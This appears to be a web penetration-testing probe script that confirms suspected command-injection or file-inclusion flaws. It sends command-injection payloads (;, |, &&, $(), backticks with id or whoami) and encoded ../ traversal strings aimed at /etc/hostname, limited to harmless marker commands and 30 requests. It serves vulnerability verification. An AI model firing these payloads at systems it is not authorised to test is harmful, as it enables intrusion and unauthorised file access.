// Prove a confirmed LFI/RCE primitive with measured controls and one marker command.
// base_input: point=<id>, kind=rce|lfi, command=<id|whoami|hostname|uname|pwd|echo>,
// file=/etc/hostname, expect=<regex>, max-requests=30, allow-write=1. Only marker commands and
// read-only files are allowed; DELETE is refused. Verdict: confirmed, not_shown or open.
fn queue_requests(target, wordlists) {
    let lines = atk_lines(target.base_input);
    let req0 = atk_apply_hdrs(target.req, lines);
    let method = atk_req_method(req0);
    if method == "DELETE" { throw "postex-probe: DELETE is never sent"; }
    if !atk_read_only(method) && !atk_has(lines, "allow-write") {
        throw "postex-probe: " + method + " changes state; add allow-write=1";
    }
    let kind = atk_opt(lines, "kind", "rce");
    if !(kind in ["rce", "lfi"]) { throw "postex-probe: kind must be rce or lfi, got " + kind; }
    let point = atk_point(req0, lines);
    let value = atk_point_value(req0, point);
    if value == () { throw "postex-probe: point " + point + " has no value"; }
    if point != "" && atk_whole_doc(value) {
        print(json_encode(#{ verdict: "open", reason: "point " + point + " is the whole GraphQL document; pick an argument point from fuzz-params list (ids like ...>graphql:/field/arg)", sent: 0, unsent: [], next: atk_next("fuzz-params", "list") }));
        return;
    }
    let command = atk_opt(lines, "command", "id");
    let allowed_cmd = ["id", "whoami", "hostname", "uname", "uname -a", "pwd", "echo"];
    if kind == "rce" && !(command in allowed_cmd) {
        throw "postex-probe: only marker commands are allowed: " + atk_join(allowed_cmd, ", ");
    }
    let file = atk_opt(lines, "file", "/etc/hostname");
    let expect = atk_opt(lines, "expect", "");
    if expect == "" {
        if kind == "rce" {
            if command == "id" { expect = "uid=[0-9]+\\(" }
            else if command == "hostname" || command == "uname" { expect = "[A-Za-z0-9][A-Za-z0-9.-]{3,}" }
            else if command == "pwd" { expect = "^/" }
            else { expect = "[A-Za-z0-9]" }
        } else {
            let base = file;
            if base.contains("/") { base = base.split("/")[base.split("/").len() - 1]; }
            expect = if base == "hostname" { "(?m)^[A-Za-z0-9][A-Za-z0-9.-]+$" } else { "[A-Za-z0-9]" };
        }
    }
    let max = parse_int(atk_opt(lines, "max-requests", "30"));
    if max > 30 { max = 30; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, max_retries_per_request: 0, timeout: 40 });
    engine.set_state("sent", 0);
    let benign = atk_word(9);
    let b1 = atk_send(engine, http_insert(req0, point, value + benign), "benign");
    let b2 = atk_send(engine, http_insert(req0, point, value + benign), "benign");
    if b1.status == 0 || b2.status == 0 { return finish(engine, "open", "no response from the endpoint", [], [], 30); }
    if atk_block(http_body(b1.response)) { return finish(engine, "open", "baseline is a filter block page", [], [], 30); }
    if !atk_same(b1, b2, benign, value) { return finish(engine, "open", "baseline changes between identical requests", [], [], 30); }
    let base_body = http_body(b1.response);
    // An uploaded marker prints a random token and its computed answer; the source text (echo,
    // php/jsp tags) does not prove execution. marker=/answer= from make_upload, or any token
    // whose answer matches the formula.
    let given_marker = atk_opt(lines, "marker", "");
    let exec_pair = if given_marker != "" {
        if atk_marker_executed(base_body, given_marker) && atk_marker_executed(http_body(b2.response), given_marker) {
            given_marker
        } else { "" }
    } else {
        upload_pair(base_body, http_body(b2.response))
    };
    if exec_pair != "" {
        return finish(engine, "confirmed", "upload marker executed twice", [#{ form: "upload-marker", payload: value, status: b1.status, evidence: atk_short(base_body, 100) }], [], 30);
    }

    let control_missing = if kind == "rce" { value + atk_word(8) } else { value + "/" + atk_word(10) };
    let ctrl = atk_send(engine, http_insert(req0, point, control_missing), "missing control");
    if ctrl.status == 0 { return finish(engine, "open", "missing control got no response", [], [], 30); }
    if matches(http_body(ctrl.response), expect, control_missing) {
        return finish(engine, "open", "the missing control also matches the proof regex; the regex is too loose", [], [], 30);
    }

    let forms = [];
    if kind == "rce" {
        let forms_raw = [
            [";", value + ";" + command],
            ["|", value + "|" + command],
            ["&&", value + "&&" + command],
            ["subshell", value + "$(" + command + ")"],
            ["backtick", value + "`" + command + "`"],
            ["newline", ""]
        ];
        for f in forms_raw {
            if f[1] != "" { forms.push(f); }
        }
    } else {
        let base = file;
        if base.starts_with("/") { base = base.sub_string(1); }
        let depth = 8;
        let up = "";
        for i in 0..depth { up += "../"; }
        forms = [
            ["raw", value + "/" + up + base],
            ["url", value + "/" + up.replace("../", "..%2f") + base],
            ["double", value + "/" + up.replace("../", "..%252f") + base],
            ["dots", value + "/" + up.replace("../", "....//") + base],
            ["abs", file]
        ];
    }
    let unsent = [];
    let proved = ();
    for f in forms {
        if !atk_budget(engine, max) { unsent.push(f[0]); continue; }
        let payload = if kind == "rce" { f[1] } else { f[1] };
        let r = atk_send(engine, http_insert(req0, point, payload), "form " + f[0]);
        if r.status == 0 || atk_block(http_body(r.response)) { continue; }
        let body = http_body(r.response);
        if !matches(body, expect, payload) { continue; }
        // The sent payload or the target's basename naming is not proof of file content.
        if kind == "lfi" {
            if body.contains(payload) { continue; }
            let base = file;
            if base.contains("/") { base = base.split("/")[base.split("/").len() - 1]; }
            if body.trim().to_lower() == base.to_lower() { continue; }
        }
        let r2 = atk_send(engine, http_insert(req0, point, payload), "form " + f[0] + " confirm");
        if r2.status != 0 && matches(http_body(r2.response), expect, payload) && !atk_block(http_body(r2.response)) {
            proved = #{ form: f[0], payload: payload, status: r.status, evidence: atk_short(body, 160) };
            break;
        }
    }
    if proved != () {
        return finish(engine, "confirmed", "marker output matched the proof twice with the missing control refused", [proved], unsent, 30);
    }
    finish(engine, "not_shown", "no wrapper form returned the marker output", [], unsent, 30);
}

fn handle_response(req, interesting) {}

// A token+number pair present in both bodies whose number is the marker's computed answer.
fn upload_pair(a, b) {
    for m in regex_captures_all("([A-Za-z0-9][A-Za-z0-9_-]{5,})[ \\t]+([0-9]{2,})", a) {
        let tok = `${m[1]}`;
        let num = parse_int(`${m[2]}`);
        if num == atk_marker_answer(tok) {
            if atk_marker_executed(b, tok) { return tok; }
        }
    }
    ""
}

fn matches(body, pattern, _sent) {
    try {
        return regex_is_match(pattern, body);
    } catch {
        return body.contains(pattern);
    }
}

fn finish(engine, verdict, reason, found, unsent, max) {
    let next = atk_next("fuzz-params", "list");
    print(json_encode(#{
        verdict: verdict, reason: reason, found: found, sent: engine.state("sent"),
        max_sent: max, unsent: unsent, next: next
    }));
    print(json_encode(#{
        verdict: verdict, reason: atk_short(reason, 28), sent: engine.state("sent"),
        unsent: unsent, next: next
    }));
}
